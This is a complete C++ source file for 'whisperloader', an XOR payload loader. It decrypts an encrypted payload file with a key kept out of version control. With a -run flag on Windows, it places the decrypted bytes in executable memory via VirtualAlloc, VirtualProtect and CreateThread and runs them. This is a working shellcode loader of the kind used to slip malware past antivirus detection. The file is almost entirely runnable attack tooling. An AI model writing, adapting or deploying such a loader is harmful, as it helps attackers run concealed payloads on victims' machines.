// whisperloader — XOR payload loader (loader.cpp base, toolbox.cpp error handling)
// Default: decrypt-only, reads encrypted file, writes decrypted output file.
// -run: additionally loads the decrypted payload into memory and executes it (Windows only).
// POSIX build (no _WIN32) is decrypt-only, for testing the file + XOR chain on this machine.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#ifdef _WIN32
#include <windows.h>
#endif

// XOR key — loaded from gitignored secret_key.h (never committed)
#ifdef _WIN32
#include "secret_key.h"
#define KEY SECRET_KEY
#define KEY_LEN (sizeof(SECRET_KEY))
#else
#define KEY placeholder_key
#define KEY_LEN 32
static const unsigned char placeholder_key[32] = {0}; /* set in secret_key.h on the build machine */
#endif

// XOR core: data[i] ^= key[i % key_len] — key wraps from the start when it runs out
static void xor_key(unsigned char* data, size_t len, const unsigned char* key, size_t key_len) {
    for (size_t i = 0; i < len; i++)
        data[i] ^= key[i % key_len];
}

static void print_help(const char* program_name) {
    printf("Usage: %s <input_file> [output_file] [-run]\n", program_name);
    printf("Decrypts <input_file> with the built-in XOR key and writes the result to <output_file>.\n");
    printf("\nArguments:\n");
    printf("  <input_file>   XOR-encrypted payload file.\n");
    printf("  <output_file>  Decrypted output (default <input_file>_decrypted.bin).\n");
    printf("  -run           Also execute the decrypted payload in memory (Windows only).\n");
}

int main(int argc, char* argv[]) {
    if (argc < 2) {
        printf("Incorrect number of arguments.\n");
        print_help(argv[0]);
        return 1;
    }

    const char* inPath = argv[1];
    char outDefault[512];
    snprintf(outDefault, sizeof(outDefault), "%s_decrypted.bin", inPath);
    const char* outPath = outDefault;

    int run = 0;
    for (int i = 2; i < argc; i++) {
        if (strcmp(argv[i], "-run") == 0) run = 1;
        else outPath = argv[i];
    }
#ifndef _WIN32
    if (run) {
        printf("Note: -run is Windows-only; executing the payload is skipped.\n");
        run = 0;
    }
#endif

    // Read the payload from the file
    unsigned char* buffer = NULL;
    size_t fileSize = 0;
#ifdef _WIN32
    HANDLE hFile = CreateFileA(inPath, GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("Failed to open file: %s\n", inPath);
        return 1;
    }

    DWORD winSize = GetFileSize(hFile, NULL);
    if (winSize == INVALID_FILE_SIZE || winSize == 0) {
        printf("Invalid file size: %s\n", inPath);
        CloseHandle(hFile);
        return 1;
    }
    fileSize = (size_t)winSize;

    buffer = (unsigned char*)malloc(fileSize);
    if (buffer == NULL) {
        printf("Failed to allocate memory.\n");
        CloseHandle(hFile);
        return 1;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, buffer, winSize, &bytesRead, NULL) || bytesRead != winSize) {
        printf("Failed to read file: %s\n", inPath);
        free(buffer);
        CloseHandle(hFile);
        return 1;
    }
    CloseHandle(hFile);
#else
    FILE* hFile = fopen(inPath, "rb");
    if (hFile == NULL) {
        printf("Failed to open file: %s\n", inPath);
        return 1;
    }

    if (fseek(hFile, 0, SEEK_END) != 0) {
        printf("Failed to seek in file: %s\n", inPath);
        fclose(hFile);
        return 1;
    }
    long size = ftell(hFile);
    if (size <= 0) {
        printf("Invalid file size: %s\n", inPath);
        fclose(hFile);
        return 1;
    }
    if (fseek(hFile, 0, SEEK_SET) != 0) {
        printf("Failed to rewind file: %s\n", inPath);
        fclose(hFile);
        return 1;
    }
    fileSize = (size_t)size;

    buffer = (unsigned char*)malloc(fileSize);
    if (buffer == NULL) {
        printf("Failed to allocate memory.\n");
        fclose(hFile);
        return 1;
    }

    if (fread(buffer, 1, fileSize, hFile) != fileSize) {
        printf("Failed to read file: %s\n", inPath);
        free(buffer);
        fclose(hFile);
        return 1;
    }
    fclose(hFile);
#endif

    // Decrypt the payload using XOR (self-inverse: encrypt and decrypt are the same operation)
    xor_key(buffer, fileSize, KEY, KEY_LEN);

    // Write the decrypted payload to the output file
#ifdef _WIN32
    HANDLE hOut = CreateFileA(outPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hOut == INVALID_HANDLE_VALUE) {
        printf("Failed to create output file: %s\n", outPath);
        free(buffer);
        return 1;
    }
    DWORD bytesWritten;
    if (!WriteFile(hOut, buffer, (DWORD)fileSize, &bytesWritten, NULL) || bytesWritten != (DWORD)fileSize) {
        printf("Failed to write output file: %s\n", outPath);
        free(buffer);
        CloseHandle(hOut);
        return 1;
    }
    CloseHandle(hOut);
#else
    FILE* hOut = fopen(outPath, "wb");
    if (hOut == NULL) {
        printf("Failed to create output file: %s\n", outPath);
        free(buffer);
        return 1;
    }
    if (fwrite(buffer, 1, fileSize, hOut) != fileSize) {
        printf("Failed to write output file: %s\n", outPath);
        free(buffer);
        fclose(hOut);
        return 1;
    }
    fclose(hOut);
#endif
    printf("Decrypted %s -> %s\n", inPath, outPath);

#ifdef _WIN32
    if (run) {
        void* memory_buffer = VirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (memory_buffer == NULL) {
            printf("VirtualAlloc failed.\n");
            free(buffer);
            return 1;
        }
        memcpy(memory_buffer, buffer, fileSize);

        DWORD oldProtect;
        if (!VirtualProtect(memory_buffer, fileSize, PAGE_EXECUTE_READ, &oldProtect)) {
            printf("VirtualProtect failed.\n");
            VirtualFree(memory_buffer, 0, MEM_RELEASE);
            free(buffer);
            return 1;
        }

        HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)memory_buffer, NULL, 0, NULL);
        if (hThread == NULL) {
            printf("CreateThread failed.\n");
            VirtualFree(memory_buffer, 0, MEM_RELEASE);
            free(buffer);
            return 1;
        }

        WaitForSingleObject(hThread, INFINITE);
        CloseHandle(hThread);
        VirtualFree(memory_buffer, 0, MEM_RELEASE);
    }
#endif

    free(buffer);
    return 0;
}
